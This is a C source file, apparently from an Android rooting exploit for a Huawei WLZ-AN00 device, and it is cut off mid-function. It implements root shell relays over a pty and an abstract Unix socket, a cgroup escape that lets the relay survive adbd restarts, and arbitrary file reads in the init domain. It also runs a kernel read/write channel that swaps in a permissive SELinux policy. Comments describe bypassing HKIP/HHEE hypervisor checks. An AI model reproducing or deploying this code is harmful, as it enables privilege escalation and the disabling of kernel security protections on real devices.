/* SPDX-License-Identifier: Apache-2.0 */
/* Modified from IonStack-HW (Copyright 2026 qwe28256, Apache-2.0) for WLZ-AN00 KernelSU. */
/*
 * relay — root shell relay (blob/run/tty/hu-sock/cgroup).
 * Layer: relay.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "relay.h"
#include "selinux_spoof.h"
#include <linux/capability.h>

void relay_blob_service(struct relay_blob_shm *b, uint32_t *last, int *bfd) {
  if (b->req == *last) {
    return;
  }
  *last = b->req;
  uint32_t op = b->off;
  b->err = 0;
  if (op == 0xffffffffu) {
    if (*bfd >= 0) {
      close(*bfd);
      *bfd = -1;
    }
    char name[129];
    memset(name, 0, sizeof(name));
    for (int i = 0; i < 127; i++) {
      name[i] = b->name[i];
    }
    *bfd = open(name, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (*bfd < 0) {
      b->err = errno;
    }
  } else if (op == 0xfffffffdU) {
    if (*bfd >= 0) {
      close(*bfd);
      *bfd = -1;
    }
  } else {
    uint32_t l = b->len;
    if (l > sizeof(b->data)) {
      l = sizeof(b->data);
    }
    if (*bfd < 0) {
      b->err = EBADF;
    } else {
      ssize_t bw = pwrite(*bfd, (const void *)b->data, l, (off_t)op);
      if (bw != (ssize_t)l) {
        b->err = errno ? errno : EIO;
      }
    }
  }
  b->done = *last;
}

/* Run a shell line inside the relay (uid 0, u:r:shell:s0) and return its
 * output + exit status through the shared page. */
void relay_run_service(struct relay_blob_shm *b, uint32_t *last) {
  if (b->run_req == *last) {
    return;
  }
  *last = b->run_req;
  char cmd[512];
  memset(cmd, 0, sizeof(cmd));
  for (int i = 0; i < 511; i++) {
    cmd[i] = b->run_cmd[i];
  }
  b->run_rc = 127;
  b->run_len = 0;
  int pf[2];
  if (pipe(pf) == 0) {
    pid_t c = fork();
    if (c == 0) {
      dup2(pf[1], STDOUT_FILENO);
      dup2(pf[1], STDERR_FILENO);
      close(pf[0]);
      close(pf[1]);
      execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
      _exit(127);
    }
    close(pf[1]);
    uint32_t total = 0;
    char buf[512];
    for (;;) {
      ssize_t r = read(pf[0], buf, sizeof(buf));
      if (r <= 0) {
        break;
      }
      if (total < sizeof(b->run_out)) {
        uint32_t n = (uint32_t)r;
        if (n > sizeof(b->run_out) - total) {
          n = (uint32_t)(sizeof(b->run_out) - total);
        }
        memcpy((void *)((char *)b->run_out + total), buf, n);
        total += n;
      }
    }
    close(pf[0]);
    int st = 0;
    waitpid(c, &st, 0);
    b->run_rc = (st >> 8) & 0xff;
    b->run_len = total;
  }
  b->run_done = *last;
}

/* ---- interactive root shell over a pty ---------------------------------- */

#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif
#ifndef TIOCSWINSZ
#define TIOCSWINSZ 0x5414
#endif
#ifndef TIOCSPTLCK
#define TIOCSPTLCK 0x40045431
#endif

#define HU_IN "/dev/.hagisk_dev/hu.in"
#define HU_OUT "/dev/.hagisk_dev/hu.out"
#define HU_WIN "/dev/.hagisk_dev/hu.win"
#define HU_CTL "/dev/.hagisk_dev/hu.ctl"
#define HU_EXIT "/dev/.hagisk_dev/hu.exit"

static void tty_stop(struct relay_tty *t) {
  if (t->master >= 0) {
    close(t->master);
    t->master = -1;
  }
  if (t->child > 0) {
    kill(t->child, SIGKILL);
    waitpid(t->child, NULL, 0);
    t->child = -1;
  }
  if (t->outfd >= 0) {
    close(t->outfd);
    t->outfd = -1;
  }
  t->active = 0;
}

static void tty_write_exit(unsigned long long nonce, int rc) {
  int f = open(HU_EXIT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (f < 0) {
    return;
  }
  char b[64];
  int n = snprintf(b, sizeof(b), "%llu %d\n", nonce, rc);
  ssize_t w = write(f, b, (size_t)n);
  (void)w;
  close(f);
}

static void hu_set_root_env(void) {
  setenv("PATH",
         "/dev/.hagisk_dev:"
         "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:"
         "/apex/com.android.virt/bin:/system_ext/bin:/system/bin:/system/xbin:"
         "/odm/bin:/vendor/bin:/vendor/xbin",
         1);
  setenv("HOME", "/dev/.hagisk_dev", 1);
  setenv("USER", "root", 1);
  setenv("LOGNAME", "root", 1);
}

#define HU_ABSTRACT_SOCK "wlz_hu_v3"

int hu_sock_init(void) {
  int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (s < 0) {
    return -1;
  }
  /* Abstract-socket name takeover: with SO_REUSEADDR a bind() to a name that
   * is already bound REPLACES the old listener, so a re-run of the exploit
   * cleanly supersedes a previous relay instead of failing with EADDRINUSE. */
  int one = 1;
  setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  int flags = fcntl(s, F_GETFL, 0);
  if (flags >= 0) {
    fcntl(s, F_SETFL, flags | O_NONBLOCK);
  }
  struct sockaddr_un sun;
  memset(&sun, 0, sizeof(sun));
  sun.sun_family = AF_UNIX;
  sun.sun_path[0] = 0;
  const char *name = HU_ABSTRACT_SOCK;
  size_t namelen = strlen(name);
  memcpy(sun.sun_path + 1, name, namelen);
  socklen_t len = (socklen_t)(sizeof(sa_family_t) + 1 + namelen);
  if (bind(s, (struct sockaddr *)&sun, len) < 0) {
    close(s);
    return -1;
  }
  if (listen(s, 8) < 0) {
    close(s);
    return -1;
  }
  return s;
}

static void hu_dbg_mark(int fd, const char *s);

static void hu_sock_handle_tty(int cfd, uint16_t rows, uint16_t cols) {
  int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
  if (m < 0) {
    hu_dbg_mark(cfd, "p0");
    close(cfd);
    _exit(1);
  }
  hu_dbg_mark(cfd, "H");
  int zero = 0;
  if (ioctl(m, TIOCSPTLCK, &zero) != 0) {
    close(m);
    close(cfd);
    _exit(1);
  }
  const char *sn = ptsname(m);
  if (!sn) {
    close(m);
    close(cfd);
    _exit(1);
  }
  int s = open(sn, O_RDWR | O_NOCTTY);
  if (s < 0) {
    close(m);
    close(cfd);
    _exit(1);
  }
  struct winsize ws;
  memset(&ws, 0, sizeof(ws));
  ws.ws_row = rows > 0 ? rows : 24;
  ws.ws_col = cols > 0 ? cols : 80;
  ioctl(m, TIOCSWINSZ, &ws);

  pid_t sh_pid = fork();
  if (sh_pid == 0) {
    setsid();
    ioctl(s, TIOCSCTTY, 0);
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);
    if (s > 2)
      close(s);
    close(m);
    close(cfd);
    int ef = open("/proc/self/attr/exec", O_WRONLY);
    if (ef >= 0) {
      write(ef, "\n", 1);
      close(ef);
    }
    gid_t grps[3] = {0, 1000, 2000};
    setgroups(3, grps);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    execl("/system/bin/toybox", "sh", "-i", (char *)NULL);
    dprintf(2, "hu: execl /system/bin/sh -i failed: %s (errno %d)\n", strerror(errno),
            errno);
    _exit(127);
  }
  close(s);

  /* Send handshake ready 'R' */
  ssize_t wr = write(cfd, "R", 1);
  (void)wr;

  /* Bidirectional forwarding between cfd and m */
  struct pollfd pfds[2];
  pfds[0].fd = cfd;
  pfds[0].events = POLLIN;
  pfds[1].fd = m;
  pfds[1].events = POLLIN;

  char buf[4096];
  for (;;) {
    pfds[0].revents = 0;
    pfds[1].revents = 0;
    int pr = poll(pfds, 2, 1000);
    if (pr < 0) {
      if (errno == EINTR)
        continue;
      break;
    }
    if (pr == 0) {
      int st;
      if (waitpid(sh_pid, &st, WNOHANG) == sh_pid) {
        break;
      }
      continue;
    }
    if (pfds[0].revents & POLLIN) {
      ssize_t n = read(cfd, buf, sizeof(buf));
      if (n <= 0)
        break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(m, buf + off, (size_t)(n - off));
        if (w <= 0)
          break;
        off += w;
      }
    }
    if (pfds[1].revents & POLLIN) {
      ssize_t n = read(m, buf, sizeof(buf));
      if (n <= 0)
        break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(cfd, buf + off, (size_t)(n - off));
        if (w <= 0)
          break;
        off += w;
      }
    }
    if (pfds[0].revents & (POLLHUP | POLLERR | POLLNVAL)) {
      break;
    }
    if (pfds[1].revents & (POLLHUP | POLLERR | POLLNVAL)) {
      break;
    }
  }
  kill(sh_pid, SIGHUP);
  close(m);
  close(cfd);
  waitpid(sh_pid, NULL, 0);
  _exit(0);
}

static void hu_dbg_mark(int fd, const char *s);

/* Commands the init-domain relay answers WITHOUT execve:
 *   @cat P   : open+read P in the CURRENT real domain (init can read
 *              /proc/cmdline, block devices, /data, ...). */
static int hu_native_cmd(int cfd, const char *cmd) {
  while (*cmd == ' ')
    cmd++;
  if (strncmp(cmd, "@cat ", 5) == 0) {
    const char *p = cmd + 5;
    while (*p == ' ')
      p++;
    int f = open(p, O_RDONLY);
    if (f < 0) {
      dprintf(cfd, "CATERR %s: %s\n", p, strerror(errno));
      return 1;
    }
    char rb[2048];
    ssize_t n;
    while ((n = read(f, rb, sizeof(rb))) > 0) {
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(cfd, rb + off, (size_t)(n - off));
        if (w <= 0)
          break;
        off += w;
      }
    }
    close(f);
    dprintf(cfd, "\nCATDONE\n");
    return 1;
  }
  return 0;
}

static void hu_sock_handle_cmd(int cfd, uint32_t len, const char *cmd) {
  if (hu_native_cmd(cfd, cmd)) {
    hu_dbg_mark(cfd, "N");
    close(cfd);
    _exit(0);
  }
  int pfd[2];
  if (pipe(pfd) != 0) {
    dprintf(cfd, "hu: pipe failed: %s\n", strerror(errno));
    close(cfd);
    _exit(1);
  }
  pid_t sh_pid = fork();
  if (sh_pid == 0) {
    close(pfd[0]);
    int devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
      dup2(devnull, 0);
      if (devnull != 0)
        close(devnull);
    }
    dup2(pfd[1], 1);
    dup2(pfd[1], 2);
    close(pfd[1]);
    close(cfd);
    DIR *d = opendir("/proc/self/fd");
    if (d) {
      int dfd = dirfd(d);
      struct dirent *de;
      while ((de = readdir(d))) {
        if (de->d_name[0] == '.')
          continue;
        int fn = atoi(de->d_name);
        if (fn > 2 && fn != dfd) {
          close(fn);
        }
      }
      closedir(d);
    }
    int ef = open("/proc/self/attr/exec", O_WRONLY);
    if (ef >= 0) {
      write(ef, "\n", 1);
      close(ef);
    }
    gid_t grps[3] = {0, 1000, 2000};
    setgroups(3, grps);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
    execl("/system/bin/toybox", "sh", "-c", cmd, (char *)NULL);
    dprintf(2, "hu: execl /system/bin/sh failed: %s (errno %d)\n", strerror(errno),
            errno);
    _exit(127);
  }
  close(pfd[1]);
  char buf[4096];
  ssize_t r;
  while ((r = read(pfd[0], buf, sizeof(buf))) > 0) {
    ssize_t off = 0;
    while (off < r) {
      ssize_t w = write(cfd, buf + off, (size_t)(r - off));
      if (w <= 0)
        break;
      off += w;
    }
  }
  close(pfd[0]);
  int st = 0;
  waitpid(sh_pid, &st, 0);
  if (WIFSIGNALED(st)) {
    dprintf(cfd, "hu: sh_pid killed sig=%d\n", WTERMSIG(st));
  }
  close(cfd);
  _exit(0);
}

static void hu_dbg_mark(int fd, const char *s) {
  static int on = -1;
  if (on < 0) {
    on = getenv("HU_DBG") ? 1 : 0;
  }
  if (on && fd >= 0) {
    ssize_t w = write(fd, s, strlen(s));
    (void)w;
  }
}

/* Move this task out of the adbd service cgroup.
 *
 * On every USB reconfiguration init stops adbd with
 * killProcessGroup(uid, adbd_pid), which SIGKILLs the whole
 * /sys/fs/cgroup/uid_<uid>/pid_<adbd> subtree -- including a relay that only
 * called setsid().  init itself lives in the root cgroup, and the root cgroup
 * is not part of that subtree, so migrating there keeps the relay (and every
 * accepted connection child) alive across unplug/replug. */
int cgroup_escape_self(void) {
  char pidbuf[16];
  int n = snprintf(pidbuf, sizeof(pidbuf), "%d", getpid());
  if (n <= 0 || n >= (int)sizeof(pidbuf))
    return 0;
  int fd = open("/sys/fs/cgroup/cgroup.procs", O_WRONLY | O_CLOEXEC);
  if (fd < 0)
    return 0;
  ssize_t w = write(fd, pidbuf, (size_t)n);
  int err = errno;
  close(fd);
  if (w == n) {
    return 1;
  }
  errno = err;
  return 0;
}

void hu_sock_pump(int srv_fd) {
  if (srv_fd < 0)
    return;
  for (;;) {
    int cfd = accept(srv_fd, NULL, NULL);
    if (cfd < 0) {
      break;
    }
    {
      /* Only root (uid 0) or adb shell (uid 2000) may use the relay. */
      struct ucred cr;
      socklen_t clen = sizeof(cr);
      unsigned peer_uid = 0xffffffffu;
      if (getsockopt(cfd, SOL_SOCKET, SO_PEERCRED, &cr, &clen) == 0)
        peer_uid = (unsigned)cr.uid;
      if (peer_uid != 0 && peer_uid != 2000) {
        dprintf(cfd, "hu: peer denied uid=%u\n", peer_uid);
        close(cfd);
        continue;
      }
    }
    pid_t sess_pid = fork();
    if (sess_pid == 0) {
      close(srv_fd);
      hu_dbg_mark(cfd, "S");
      char mode = 0;
      if (read(cfd, &mode, 1) != 1) {
        dprintf(cfd, "hu: e1 errno=%d\n", errno);
        close(cfd);
        _exit(1);
      }
      hu_dbg_mark(cfd, "M");
      if (mode == 'T') {
        uint16_t ws[2] = {24, 80};
        if (read(cfd, ws, sizeof(ws)) != (ssize_t)sizeof(ws)) {
          ws[0] = 24;
          ws[1] = 80;
        }
        hu_dbg_mark(cfd, "T");
        hu_sock_handle_tty(cfd, ws[0], ws[1]);
      } else if (mode == 'C') {
        uint32_t len = 0;
        if (read(cfd, &len, sizeof(len)) != (ssize_t)sizeof(len) || len > 65536) {
          hu_dbg_mark(cfd, "e2:");
          close(cfd);
          _exit(1);
        }
        hu_dbg_mark(cfd, "L");
        char *cmd = malloc(len + 1);
        if (!cmd) {
          close(cfd);
          _exit(1);
        }
        size_t off = 0;
        while (off < len) {
          ssize_t r = read(cfd, cmd + off, len - off);
          if (r <= 0)
            break;
          off += (size_t)r;
        }
        cmd[off] = 0;
        hu_dbg_mark(cfd, "K");
        hu_sock_handle_cmd(cfd, len, cmd);
      } else {
        hu_dbg_mark(cfd, "e0:");
      }
      close(cfd);
      _exit(0);
    }
    close(cfd);
  }
}

/* Spawn `/system/bin/sh -i` (uid 0, u:r:shell:s0) on a fresh pty. */
static void tty_start(struct relay_tty *t, unsigned long long nonce, int rows, int cols) {
  tty_stop(t);
  int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
  if (m < 0) {
    return;
  }
  int zero = 0;
  if (ioctl(m, TIOCSPTLCK, &zero) != 0) {
    close(m);
    return;
  }
  const char *sn = ptsname(m);
  if (!sn) {
    close(m);
    return;
  }
  int s = open(sn, O_RDWR | O_NOCTTY);
  if (s < 0) {
    close(m);
    return;
  }
  struct winsize ws;
  memset(&ws, 0, sizeof(ws));
  ws.ws_row = rows > 0 ? (unsigned short)rows : 24;
  ws.ws_col = cols > 0 ? (unsigned short)cols : 80;
  ioctl(m, TIOCSWINSZ, &ws);
  int of = open(HU_OUT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (of < 0) {
    close(s);
    close(m);
    return;
  }
  fchmod(of, 0666);
  /* Do NOT truncate hu.in here: the client truncates it before sending
   * "start", and truncating now would drop keystrokes typed in between. */
  int ex = open(HU_EXIT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (ex >= 0) {
    fchmod(ex, 0666);
    close(ex);
  }
  pid_t c = fork();
  if (c == 0) {
    setsid();
    ioctl(s, TIOCSCTTY, 0);
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);
    if (s > 2) {
      close(s);
    }
    close(m);
    setgroups(0, NULL);
    setgid(0);
    setuid(0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    _exit(127);
  }
  close(s);
  fcntl(m, F_SETFL, O_NONBLOCK);
  t->master = m;
  t->child = c;
  t->outfd = of;
  t->in_pos = 0;
  t->nonce = nonce;
  t->rows = ws.ws_row;
  t->cols = ws.ws_col;
  t->active = 1;
}

/* Move bytes between the pty and the hu.* files; handle start/stop/win/exit. */
void tty_pump(struct relay_tty *t) {
  char b[4096];
  char cb[128];
  int cf = open(HU_CTL, O_RDONLY);
  if (cf >= 0) {
    ssize_t n = read(cf, cb, sizeof(cb) - 1);
    close(cf);
    size_t cn = n > 0 ? (size_t)n : 0;
    cb[cn] = 0;
    if (strncmp(cb, "start", 5) == 0) {
      unsigned long long nonce = 0;
      int r = 0, c = 0;
      if (sscanf(cb, "start %llu %d %d", &nonce, &r, &c) == 3 && nonce &&
          nonce != t->nonce) {
        tty_start(t, nonce, r, c);
        return;
      }
    } else if (strncmp(cb, "stop", 4) == 0) {
      if (t->active) {
        tty_stop(t);
      }
      return;
    }
  }
  if (!t->active) {
    return;
  }
  for (;;) {
    ssize_t r = read(t->master, b, sizeof(b));
    if (r > 0) {
      if (t->outfd >= 0) {
        ssize_t w = write(t->outfd, b, (size_t)r);
        (void)w;
      }
      continue;
    }
    if (r < 0 && (errno == EAGAIN || errno == EINTR)) {
      break;
    }
    break;
  }
  struct stat st;
  if (stat(HU_IN, &st) == 0) {
    if (st.st_size < t->in_pos) {
      t->in_pos = st.st_size;
    }
    if (st.st_size > t->in_pos) {
      int f = open(HU_IN, O_RDONLY);
      if (f >= 0) {
        for (;;) {
          ssize_t n = pread(f, b, sizeof(b), (off_t)t->in_pos);
          if (n <= 0) {
            break;
          }
          ssize_t off = 0;
          while (off < n) {
            ssize_t w = write(t->master, b + off, (size_t)(n - off));
            if (w <= 0) {
              break;
            }
            off += w;
          }
          t->in_pos += n;
          if ((long)st.st_size <= t->in_pos) {
            break;
          }
        }
        close(f);
      }
    }
  }
  int wf = open(HU_WIN, O_RDONLY);
  if (wf >= 0) {
    ssize_t n = read(wf, b, sizeof(b) - 1);
    close(wf);
    if (n > 0) {
      b[n] = 0;
      int r = 0, c = 0;
      if (sscanf(b, "%d %d", &r, &c) == 2 && r > 0 && c > 0 &&
          (r != t->rows || c != t->cols)) {
        struct winsize ws;
        memset(&ws, 0, sizeof(ws));
        ws.ws_row = (unsigned short)r;
        ws.ws_col = (unsigned short)c;
        ioctl(t->master, TIOCSWINSZ, &ws);
        t->rows = r;
        t->cols = c;
      }
    }
  }
  int stt = 0;
  pid_t w = waitpid(t->child, &stt, WNOHANG);
  if (w == t->child) {
    /* Drain anything still buffered in the pty before announcing exit. */
    for (;;) {
      ssize_t r = read(t->master, b, sizeof(b));
      if (r > 0) {
        if (t->outfd >= 0) {
          ssize_t wr = write(t->outfd, b, (size_t)r);
          (void)wr;
        }
        continue;
      }
      break;
    }
    tty_write_exit(t->nonce, (stt >> 8) & 0xff);
    if (t->master >= 0) {
      close(t->master);
      t->master = -1;
    }
    if (t->outfd >= 0) {
      close(t->outfd);
      t->outfd = -1;
    }
    t->active = 0;
    t->child = -1;
  }
}

/* ---- gid-0 root shell -------------------------------------------------- *
 * HKIP evaluates the *parent's* creds in copy_process() (hkip_check_xid_root)
 * before hkip_init_task() enrolls the child's bits, so a live process with
 * gid==0 but an unset gid bit is killed before it can ever exec or fork.
 * The enrollment itself is an HHEE HVC the hypervisor accepts for any caller
 * (see the Taszk HHEE article) — kernel threads with init_cred (gid 0) are
 * enrolled this way on every fork, which is why the system boots at all.
 *
 * hkip_get_task_bit() short-circuits on task_pid_nr(current)==0 and returns
 * the caller-supplied default (true), and hkip_set_task_bit() skips pid 0
 * entirely.  So: patch our own task->pid to 0, zero the gid family in our
 * cred, then fork.  The fork check now passes, and hkip_init_task() sets the
 * gid bit on the fresh child through the normal kernel path.  The child execs
 * the shell with a real pid, gid 0 and an enrolled bit.
 */

/* ---- persistent kernel RW channel (@wlz_rw_v1) -------------------------- *
 * HBN @hbn-rw parity: a resident abstract-socket RPC served by the relay
 * process, which keeps the configfs kernel read/write fd across the whole
 * boot.  Only uid 0 may connect (the hu command channel keeps its own
 * uid 0/2000 policy; guard closes that one and leaves this one alive).
 *
 * Protocol (one line per request, text reply):
 *   help
 *   info                          -> pid=<p> rw_fd=<fd> slide=0x<hex>
 *   read <hexaddr> <len>          -> <hex bytes>
 *   write <hexaddr> <hex>         -> OK <n>
 *   task                          -> procfs pid=<p> comm=<name> list
 *   priv avcback                  -> restore selinux_state.avc to native
 *   priv unperm                   -> restore stock policy + avc pointers
 *   priv perm                     -> re-install payload permissive policydb
 *   priv refresh                  -> re-sync sidtab pointer
 *   priv su <cmd>                 -> run cmd as root shell (u:r:shell)
 *   exec <cmd>                    -> same as priv su
 *   huoff                         -> close the legacy wlz_hu_v3 channel
 */
#define RW_ABSTRACT_SOCK "wlz_rw_v1"
#define RW_ORIG_FILE "/data/local/tmp/wlz_orig_policy"
#define RW_LINE_MAX 4096

static volatile sig_atomic_t g_hu_off;

static void rw_hu_off_sig(int sig) {
  (void)sig;
  g_hu_off = 1;
}

void relay_install_hu_off_handler(void) {
  signal(SIGUSR1, rw_hu_off_sig);
}

int relay_hu_off_requested(void) {
  if (!g_hu_off) {
    return 0;
  }
  g_hu_off = 0;
  return 1;
}

void relay_tty_force_stop(struct relay_tty *t) {
  if (t) {
    tty_stop(t);
  }
}

static int rw_hexval(int c) {
  if (c >= '0' && c <= '9')
    return c - '0';
  if (c >= 'a' && c <= 'f')
    return c - 'a' + 10;
  if (c >= 'A' && c <= 'F')
    return c - 'A' + 10;
  return -1;
}

static size_t rw_parse_hex(const char *s, unsigned char *out, size_t max) {
  size_t n = 0;
  while (s[0] && s[0] != '\n' && n < max) {
    int hi = rw_hexval((unsigned char)s[0]);
    if (hi < 0) {
      break;
    }
    if (s[1]) {
      int lo = rw_hexval((unsigned char)s[1]);
      if (lo >= 0) {
        out[n++] = (unsigned char)((hi << 4) | lo);
        s += 2;
        continue;
      }
    }
    out[n++] = (unsigned char)hi;
    s++;
  }
  return n;
}

static int rw_addr_ok(uint64_t a) {
  return a >= 0xffff800000000000ULL;
}

static uint64_t rw_kread_u64(int fd, uint64_t addr) {
  uint64_t v = 0;
  if (configfs_read_once(fd, (uintptr_t)addr, &v, sizeof(v)) !=
      (ssize_t)sizeof(v)) {
    return 0;
  }
  return v;
}

static int rw_kwrite(int fd, uint64_t addr, const void *buf, size_t len) {
  if (!rw_addr_ok(addr)) {
    errno = EFAULT;
    return -1;
  }
  return configfs_write_once(fd, (uintptr_t)addr, buf, len) == (ssize_t)len ? 0
                                                                          : -1;
}

static uint64_t rw_read_orig_policy(void) {
  FILE *f = fopen(RW_ORIG_FILE, "r");
  unsigned long long v = 0;
  if (!f) {
    return 0;
  }
  if (fscanf(f, "%llx", &v) != 1) {
    v = 0;
  }
  fclose(f);
  return (uint64_t)v;
}

static uintptr_t rw_state_addr(void) {
  return canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
}

static uint64_t rw_native_avc_addr(void) {
  return (uint64_t)canon_addr(KIMAGE_TEXT_BASE + SELINUX_AVC_OFF);
}

/* which: 0 = both policy+avc, 1 = avc only, 2 = policy only (HBN parity). */
static int rw_restore_ptr(int fd, int which, FILE *out) {
  uint64_t orig = rw_read_orig_policy();
  uintptr_t state = rw_state_addr();
  uint64_t native_avc = rw_native_avc_addr();

  if (!orig || !rw_addr_ok(orig)) {
    fprintf(out, "no originals recorded (reboot needed)\n");
    return -1;
  }
  if (which != 2) {
    if (rw_kwrite(fd, (uint64_t)state + SELINUX_STATE_AVC_OFF, &native_avc,
                  sizeof(native_avc)) != 0) {
      fprintf(out, "restore avc write failed\n");
      return -1;
    }
  }
  if (which != 1) {
    if (rw_kwrite(fd, (uint64_t)state + SELINUX_POLICY_OFF, &orig,
                  sizeof(orig)) != 0) {
      fprintf(out, "restore policy write failed\n");
      return -1;
    }
  }
  fprintf(out, "restored avc=%llx policy=%llx (which=%d)\n",
          (unsigned long long)native_avc, (unsigned long long)orig, which);
  return 0;
}

static int rw_refresh(int fd, FILE *out) {
  uint64_t orig = rw_read_orig_policy();
  uintptr_t state = rw_state_addr();
  uint64_t sidtab = 0, cur = 0, back = 0;

  if (!orig || !rw_addr_ok(orig)) {
    fprintf(out, "refresh: no stock policy record\n");
    return -1;
  }
  if (configfs_read_once(fd, (uintptr_t)orig, &sidtab, 8) != 8 || !sidtab) {
    fprintf(out, "refresh: stock sidtab read failed\n");
    return -1;
  }
  if (configfs_read_once(fd, state + SELINUX_POLICY_OFF, &cur, 8) != 8 || !cur) {
    fprintf(out, "refresh: current policy read failed\n");
    return -1;
  }
  if (rw_kwrite(fd, cur, &sidtab, 8) != 0) {
    fprintf(out, "refresh: sidtab write failed\n");
    return -1;
  }
  if (configfs_read_once(fd, cur, &back, 8) != 8 || back != sidtab) {
    fprintf(out, "refresh: clone_sidtab verify failed\n");
    return -1;
  }
  fprintf(out, "refresh: clone_sidtab=%016llx ok\n",
          (unsigned long long)back);
  return 0;
}

static int rw_install_permissive(int fd, FILE *out) {
  uint64_t orig = rw_read_orig_policy();
  uintptr_t state = rw_state_addr();
  uint64_t cur = 0, now = 0;

  if (!orig || !rw_addr_ok(orig)) {
    fprintf(out, "perm: no stock policy record\n");
    return -1;
  }
  if (configfs_read_once(fd, state + SELINUX_POLICY_OFF, &cur, 8) != 8 ||
      !cur) {
    fprintf(out, "perm: policy read failed\n");
    return -1;
  }
  if (cur != orig) {
    fprintf(out, "permissive already active (policy=%#llx)\n",
            (unsigned long long)cur);
    return 0;
  }
  /* pr_info() inside hvc3_fake_policydb writes to stdout, which the relay
   * detached to /dev/null; replies go through the client FILE*. */
  hvc3_fake_policydb(fd, page_base, orig, 0);
  if (configfs_read_once(fd, state + SELINUX_POLICY_OFF, &now, 8) != 8 ||
      !now || now == orig) {
    fprintf(out, "perm failed\n");
    return -1;
  }
  fprintf(out, "permissive installed: policy %#llx -> clone=%#llx\n",
          (unsigned long long)orig, (unsigned long long)now);
  return 0;
}

#ifndef PR_CAP_AMBIENT
#define PR_CAP_AMBIENT 47
#define PR_CAP_AMBIENT_RAISE 2
#endif
#ifndef _LINUX_CAPABILITY_VERSION_3
#define _LINUX_CAPABILITY_VERSION_3 0x20080522
#endif
#ifndef CAP_LAST_CAP
#define CAP_LAST_CAP 40
#endif
#define RW_HKIP_FULL_CAPS 0x1ffffffffffULL

static int rw_cap_read(uint64_t *eff, uint64_t *prm, uint64_t *inh) {
  struct __user_cap_header_struct hdr;
  struct __user_cap_data_struct data[2];

  memset(&hdr, 0, sizeof(hdr));
  memset(data, 0, sizeof(data));
  hdr.version = _LINUX_CAPABILITY_VERSION_3;
  hdr.pid = 0;
  if (syscall(SYS_capget, &hdr, data) != 0) {
    return -1;
  }
  if (eff) {
    *eff = ((uint64_t)data[1].effective << 32) | data[0].effective;
  }
  if (prm) {
    *prm = ((uint64_t)data[1].permitted << 32) | data[0].permitted;
  }
  if (inh) {
    *inh = ((uint64_t)data[1].inheritable << 32) | data[0].inheritable;
  }
  return 0;
}

static int rw_cap_set_full(void) {
  struct __user_cap_header_struct hdr;
  struct __user_cap_data_struct data[2];

  memset(&hdr, 0, sizeof(hdr));
  memset(data, 0, sizeof(data));
  hdr.version = _LINUX_CAPABILITY_VERSION_3;
  data[0].effective = 0xffffffffU;
  data[0].permitted = 0xffffffffU;
  data[0].inheritable = 0xffffffffU;
  data[1].effective = 0x1ffU;
  data[1].permitted = 0x1ffU;
  data[1].inheritable = 0x1ffU;
  return syscall(SYS_capset, &hdr, data);
}

/* HBN hbn_escalate_child_hkip parity, adapted to WLZ CONFIG_HARDENED_USERCOPY:
 * task_struct/cred live in dedicated SLUB caches without usercopy whitelists,
 * so reading/writing them through the configfs copy primitive would trigger
 * usercopy_abort.  The relay already holds a uid 0 / full-cap cred; the child
 * therefore performs the same HKIP-visible transition with standard syscalls:
 *   setgroups(0,NULL) -> setresgid(0) -> setresuid(0) -> verify full caps
 *   (capset full + ambient raise) -> setgroups(1,{3009}) for /proc visibility.
 * The permissive window + immediate native-AVC restore around it follow HBN. */
static int rw_escalate_hkip(int fd, FILE *out) {
  uint64_t eff = 0, prm = 0, inh = 0;
  gid_t keep = 3009;
  int r1, r2, r3, sgr;

  prctl(PR_SET_NAME, "wlz43499", 0, 0, 0);
  errno = 0;
  r1 = setgroups(0, NULL);
  r2 = setresgid(0, 0, 0);
  r3 = setresuid(0, 0, 0);
  if (r1 != 0 || r2 != 0 || r3 != 0 || getuid() != 0 || geteuid() != 0) {
    fprintf(out, "root transition failed sg=%d d=%d u=%d errno=%d\n", r1, r2,
            r3, errno);
    return -1;
  }
  if (rw_cap_read(&eff, &prm, &inh) != 0) {
    fprintf(out, "capget failed errno=%d\n", errno);
    return -1;
  }
  if ((eff & RW_HKIP_FULL_CAPS) != RW_HKIP_FULL_CAPS ||
      (prm & RW_HKIP_FULL_CAPS) != RW_HKIP_FULL_CAPS) {
    int c;

    if (rw_cap_set_full() != 0) {
      fprintf(out, "capset full failed errno=%d\n", errno);
      return -1;
    }
    for (c = 0; c <= CAP_LAST_CAP; c++) {
      (void)prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0);
    }
    (void)rw_cap_read(&eff, &prm, &inh);
  }
  errno = 0;
  sgr = setgroups(1, &keep);
  fprintf(out,
          "cred_uid=%d euid=%d cap_eff=%llx cap_prm=%llx setgroups3009=%d e=%d\n",
          (int)getuid(), (int)geteuid(), (unsigned long long)eff,
          (unsigned long long)prm, sgr, errno);
  /* HBN parity: clear check_root SETIDS counters right after the
   * AID_SHELL/third-party -> uid 0 transition, before exec. */
